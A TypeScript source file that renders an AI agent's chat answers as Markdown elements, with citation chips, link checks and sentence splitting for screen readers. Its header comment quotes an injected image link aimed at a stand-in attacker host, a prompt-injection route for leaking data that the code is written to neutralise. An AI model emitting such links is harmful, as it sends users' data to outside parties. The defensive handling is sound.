/**
 * An Ask the agent answer as the page draws it (SAG-09 step 8), without React.
 *
 * - The text is Markdown, read by SPC-05's comment reader (`parseCommentInline`) plus headings, and drawn as elements,
 *   never as HTML: raw HTML shows as the text it is; an image is never loaded, only its alt text shows (so an injected
 *   `![x](https://attacker.example/?q=<data>)` sends nothing out); a link shows its full address and opens only on a
 *   click, in a new tab with `rel="noopener noreferrer"`, and only for `http`, `https` and `mailto` (SPC-15's
 *   `isSafeHref`).
 * - Citations: the server keeps in the text only the markers it made a citation of (`citations[].marker`); each
 *   becomes a chip. While an answer streams its markers are not resolved yet, so they are hidden, as is the fenced
 *   `json` block of its proposals (the server takes it out when the answer ends).
 * - A doc chip leads to the document at the cited heading (`#<slug>`), a kb chip to the project's knowledge files, a
 *   code chip to the file at the commit the turn read: only an `https` (or `http`) address the server made, never
 *   one with `..`.
 * - The live region reads whole sentences, not every piece of text (`sentencesOf`).
 */
import { isSafeHref } from '@nexgile/spec-editor/links'
import type { AgentChatCitation } from '@nexgile/platform-client'
import { guidesAsLinks } from '@nexgile/shared/docs/guide-links'
import { citedLinksAsCitations, codeReferencesAsCitations } from '@nexgile/spec-model/code-reference'
import { isListLine, listFrom, tableFrom, type LineList, type LineTable } from '../../comments/line-blocks'
import { emphasisOf, parseCommentInline, readEntities, type CommentInline, type FileLinks } from '../../comments/read-markdown'
import { knowledgeFilePath, knowledgeNotePath, ownDocPath, specPartPath, workItemPath } from '../../paths'

export type AnswerInline = CommentInline | { type: 'citation'; index: number }

/** A list: each item with the list nested under it (GRN-5.1: a feature tree's next level), if any. */
export type AnswerList = LineList<AnswerInline>

export type AnswerBlock =
  | { type: 'heading'; level: number; content: AnswerInline[] }
  | { type: 'paragraph'; content: AnswerInline[] }
  | AnswerList
  | LineTable<AnswerInline>
  /** A fenced block: its language (`mermaid`, …; null without one), and whether its closing fence came (a streaming answer's may not yet). */
  | { type: 'code'; text: string; lang: string | null; closed: boolean }

/** A marker as the prompt asks for it (`[doc:…]`, `[kb:…]`, `[code:…]`, `[item:…]`, `[file:…]`, `[web:…]`), with the space before it. */
const MARKER = /[ \t]*\[(?:doc|kb|code|item|file|web):[^\]\n]{1,600}\]/g
/** Markers alone in backticks or bold, as a model writes some of them: the marks go with them, or they would stand there for nothing. */
const MARKED_MARKER = /[ \t]*(`{1,2}|\*{1,3})(?:[ \t]*\[(?:doc|kb|code|item|file|web):[^\]\n]{1,600}\][,;]?)+[ \t]*\1/g
/** The start of a marker at the very end of streaming text (the rest has not arrived yet). */
const PARTIAL_MARKER = /\[(?:d(?:o(?:c)?)?|k(?:b)?|c(?:o(?:d(?:e)?)?)?|i(?:t(?:e(?:m)?)?)?|f(?:i(?:l(?:e)?)?)?|w(?:e(?:b)?)?)?(?::[^\]\n]{0,600})?$/
/** Backticks or bold opened for a marker that is still arriving (the marker itself is gone by then). */
const PARTIAL_MARKS = /(^|[ \t])(?:`{1,2}|\*{1,3})$/
/** A link opened for a marker that is still arriving (`[line 41](`, the marker itself is gone by then). */
const PARTIAL_LINK = /\[([^[\]\n]{0,300})\]\([ \t]*<?$/
/** The same for a document's link (`#[[file:…`). */
const PARTIAL_REFERENCE = /[ \t]*#\[(?:\[(?:[^\]\n]{0,600}\]?)?)?$/
/** Placeholders for citations inside the text while it is read (never typed by anyone: a NUL). */
const SLOT = /\u0000(\d{1,3})\u0000/g

/**
 * What of an answer's text shows: a streaming answer without its markers, a marker still arriving, and its proposals
 * block (from a ```json fence on); a finished answer as the server stored it.
 */
export function visibleAnswerText(text: string, streaming: boolean): string {
  if (!streaming) return text
  let out = text
  const fence = out.search(/(^|\n)\s{0,3}```json\b/)
  if (fence !== -1) out = out.slice(0, fence)
  // a marker goes with the space before it, so "asked [doc:…]." reads "asked."
  return codeReferencesAsCitations(guidesAsLinks(out))
    .replace(PARTIAL_REFERENCE, '')
    .replace(MARKED_MARKER, '')
    .replace(MARKER, '')
    .replace(PARTIAL_MARKER, '')
    .replace(PARTIAL_MARKS, '$1')
    .replace(PARTIAL_LINK, '$1')
    .replace(/[ \t]+\n/g, '\n')
}

const HEADING = /^\s{0,3}(#{1,6})\s+(?:(?:#+\s*)?$|(?!\s)(.+?)(?<!\s)\s*(?:(?<!#)#+\s*)?$)/

function inlineOf(text: string, files: FileLinks): AnswerInline[] {
  const out: AnswerInline[] = []
  for (const part of parseCommentInline(text, files)) {
    // a citation's placeholder stays whole in a text part (the reader never splits a NUL); one inside bold, italic,
    // code or a link's words comes right after that part
    if (part.type !== 'text') {
      const isStyled = part.type === 'strong' || part.type === 'em' || part.type === 'strike'
      const words = isStyled || part.type === 'code' || part.type === 'link' ? part.text : ''
      const inside = [...words.matchAll(SLOT)].map((m) => Number(m[1]))
      const rest = inside.length > 0 ? words.replace(SLOT, '') : words
      // a citation the model put in backticks or bold is the whole of that part: nothing of it is left to draw
      if (inside.length === 0) out.push(part)
      else if (rest.trim() !== '' || part.type === 'link') out.push(isStyled ? emphasisOf(part.type, rest, files) : ({ ...part, text: rest } as CommentInline))
      for (const index of inside) out.push({ type: 'citation', index })
      continue
    }
    let at = 0
    for (const m of part.text.matchAll(SLOT)) {
      if (m.index! > at) out.push({ type: 'text', text: part.text.slice(at, m.index) })
      out.push({ type: 'citation', index: Number(m[1]) })
      at = m.index! + m[0].length
    }
    if (at < part.text.length) out.push({ type: 'text', text: part.text.slice(at) })
  }
  return out
}

/** Fences a model writes a table's data in: those of the Agents area (`datatable`, `spreadsheet`), and what it makes of them. */
const DATA_FENCES = new Set(['datatable', 'spreadsheet', 'table'])

/**
 * The table a block of data stands for, as `{"title", "columns", "rows"}` (a column its name, or its key and label; a
 * row its cells in order, or by key): this page has no data block of its own, so a person would read the JSON. Its title
 * is a paragraph over it. Null when the text is anything else.
 */
function dataTable(text: string, inline: (words: string) => AnswerInline[]): AnswerBlock[] | null {
  let data: unknown
  try {
    // a citation's placeholder holds a NUL, which a JSON string may only hold escaped
    data = JSON.parse(text.replaceAll('\u0000', '\\u0000'))
  } catch {
    return null
  }
  const { title, columns, rows } = (data ?? {}) as Record<string, unknown>
  if (!Array.isArray(columns) || columns.length === 0 || !Array.isArray(rows)) return null
  const heads: { key: string; label: string }[] = []
  for (const column of columns as unknown[]) {
    const { key, label } = (typeof column === 'string' ? { key: column } : (column ?? {})) as Record<string, unknown>
    if (typeof key !== 'string') return null
    heads.push({ key, label: typeof label === 'string' ? label : key })
  }
  const cells: AnswerInline[][][] = []
  for (const row of rows as unknown[]) {
    if (row === null || typeof row !== 'object') return null
    cells.push(
      heads.map(({ key }, i) => {
        const value: unknown = Array.isArray(row) ? row[i] : (row as Record<string, unknown>)[key]
        return inline(value === null || value === undefined ? '' : typeof value === 'object' ? JSON.stringify(value) : String(value))
      }),
    )
  }
  const table: AnswerBlock = { type: 'table', head: heads.map((h) => inline(h.label)), rows: cells }
  return typeof title === 'string' && title.trim() !== '' ? [{ type: 'paragraph', content: inline(title) }, table] : [table]
}

/** An answer's text as blocks, its citations' markers as `citation` parts (by their index in `citations`). */
export function answerBlocks(text: string, citations: readonly Pick<AgentChatCitation, 'marker'>[] = [], files: FileLinks = 'address'): AnswerBlock[] {
  const inline = (words: string) => inlineOf(words, files)
  // a NUL typed by anyone is dropped, so only the placeholders below are read as citations (and the bar's of a table)
  // an answer that was stored before the server read a link to a citation as that citation still has the link
  let body = citedLinksAsCitations(text.replace(/\r\n?/g, '\n').replace(/[\u0000\u0001]/g, ''))
  citations.forEach((c, i) => {
    if (c.marker) body = body.split(c.marker).join(`\u0000${i}\u0000`)
  })
  const lines = body.split('\n')
  const blocks: AnswerBlock[] = []
  let paragraph: string[] = []
  const flush = () => {
    if (paragraph.length > 0) blocks.push({ type: 'paragraph', content: inline(paragraph.join('\n')) })
    paragraph = []
  }
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i]!
    if (/^\s{0,3}```/.test(line)) {
      flush()
      const lang = /^\s{0,3}```\s*([A-Za-z][\w-]*)/.exec(line)?.[1]?.toLowerCase() ?? null
      const code: string[] = []
      i++
      while (i < lines.length && !/^\s{0,3}```\s*$/.test(lines[i]!)) code.push(lines[i++]!)
      const table = i < lines.length && lang !== null && DATA_FENCES.has(lang) ? dataTable(code.join('\n'), inline) : null
      if (table) blocks.push(...table)
      else blocks.push({ type: 'code', text: code.join('\n').replace(SLOT, ''), lang, closed: i < lines.length })
      continue
    }
    const found = tableFrom(lines, i, inline)
    if (found) {
      flush()
      blocks.push(found.table)
      i = found.next - 1
      continue
    }
    const heading = HEADING.exec(line)
    if (heading) {
      flush()
      blocks.push({ type: 'heading', level: heading[1]!.length, content: inline(heading[2] ?? '') })
      continue
    }
    if (isListLine(line)) {
      flush()
      const { list, next } = listFrom(lines, i, inline)
      blocks.push(list)
      i = next - 1
      continue
    }
    if (line.trim() === '') flush()
    else paragraph.push(line)
  }
  flush()
  return blocks
}

/** AGT-8: the site of a web citation, without `www.`; null when the address does not parse. */
export function webHost(url: string): string | null {
  try {
    return new URL(url).hostname.replace(/^www\./, '') || null
  } catch {
    return null
  }
}

/** Where a page of the project is (the address of the page the chat is on). */
export interface ChatPlace {
  orgSlug: string
  projectKey: string
}

/** The path of an address that leads to a page of this app (`/o/…`), which an agent gives as its tools answer it; null for any other. */
export function appPageOf(href: string, origin = typeof window === 'undefined' ? null : window.location.origin): string | null {
  if (origin === null || !URL.canParse(href, origin)) return null
  const url = new URL(href, origin)
  return url.origin === origin && url.pathname.startsWith('/o/') ? `${url.pathname}${url.search}${url.hash}` : null
}

/** Where a citation leads, or null (its chip then is text only). */
export function citationHref(c: AgentChatCitation, place: ChatPlace | null): string | null {
  if (c.kind === 'code') {
    // the server made it from a repository connected to the project; checked again here
    if (!/^https?:\/\//i.test(c.url) || !isSafeHref(c.url) || c.url.includes('/../') || c.path.split('/').includes('..')) return null
    return c.url
  }
  // AGT-4.2: a file the person attached to the chat (its chip names it; the chat panel opens it)
  if (c.kind === 'file') return null
  // AGT-8: a web page the answer's tools listed or read (the server kept only those); checked again here
  if (c.kind === 'web') return /^https?:\/\//i.test(c.url) && isSafeHref(c.url) ? c.url : null
  if (!place) return null
  // TRC-6: the sentence it rests on, in the version that was read
  if (c.kind === 'kb') return knowledgeFilePath(place.orgSlug, place.projectKey, c.fileId, c)
  // AGT-1: a work item of the chat's project
  if (c.kind === 'item') return workItemPath(place.orgSlug, place.projectKey, c.key)
  // KB-3: a page of the knowledge opens by its document's id
  if (c.documentKind === 'knowledge') return knowledgeNotePath(place.orgSlug, c.documentId)
  const hash = c.blockId ? `#${encodeURIComponent(c.blockId)}` : ''
  const ofSpec = c.specSlug ? specPartPath(place.orgSlug, place.projectKey, c.specSlug, { kind: c.documentKind, documentId: c.documentId }) : null
  if (ofSpec) return `${ofSpec}${hash}`
  if (c.documentName) return `${ownDocPath(place.orgSlug, place.projectKey, { kind: c.documentKind, name: c.documentName })}${hash}`
  return null
}

/**
 * A chip's words: the document and its heading, the knowledge file and its section, the file and its line, the work
 * item's key and title, or the web page's title and its site (so the chip says where it leads).
 */
export function citationLabel(c: AgentChatCitation): string {
  if (c.kind === 'web') {
    const host = webHost(c.url)
    return !host || c.title === host ? (host ?? c.url) : `${c.title} · ${host}`
  }
  // RPO-10: a file of a release says which release: the same file is another one today
  if (c.kind === 'code') return `${c.repository}/${c.path}${c.line ? `:${c.line}` : ''}${c.release ? ` · ${c.release}` : ''}`
  if (c.kind === 'kb') return c.section ? `${c.title} › ${c.section}` : c.title
  if (c.kind === 'item') return `${c.key} ${c.title}`
  if (c.kind === 'file') return c.name
  const doc = c.specName ? `${c.specName} › ${c.title}` : c.title
  return c.blockId ? `${doc} › ${c.heading ?? c.blockId}` : doc
}

/**
 * The whole sentences of an answer's text, as plain words, for the live region: while it streams, the last one
 * counts only once a sentence end follows it; once it ended, all of it.
 */
export function sentencesOf(text: string, done: boolean): string[] {
  const words = text
    .replace(/```[\s\S]*?(```|$)/g, ' ')
    // a table is read row by row: its rule is nothing to read, and a row ends like a sentence
    .replace(/^[ \t]*\|[ \t:|-]+\|[ \t]*$/gm, ' ')
    .replace(/^[ \t]*\|(.+)\|[ \t]*$/gm, (_, row: string) => `${row.split('|').map((cell) => cell.trim()).filter(Boolean).join(', ')}. `)
    .replace(/!\[([^\]\n]*)\]\([^)\n]*\)/g, '$1')
    .replace(/\[([^\]\n]+)\]\([^)\n]*\)/g, '$1')
    .replace(/[#*`>_]+/g, ' ')
  const plain = readEntities(words).replace(/\s+/g, ' ').trim()
  const out: string[] = []
  let [from, end] = [0, 0]
  // only the ends are looked for: an expression for whole sentences stood still for seconds at a line of 3,000 dots
  for (const { index } of plain.matchAll(/[.!?](?=\s|$)/g)) {
    // a sign alone at the very start ends nothing
    if (index === from) {
      from = index + 1
      continue
    }
    // while streaming, a sentence at the very end may still go on ("1." of "1.5")
    if (!done && index + 1 === plain.length) break
    out.push(plain.slice(from, index + 1).trim())
    from = end = index + 1
  }
  if (done && end < plain.length && plain.slice(end).trim()) out.push(plain.slice(end).trim())
  return out
}
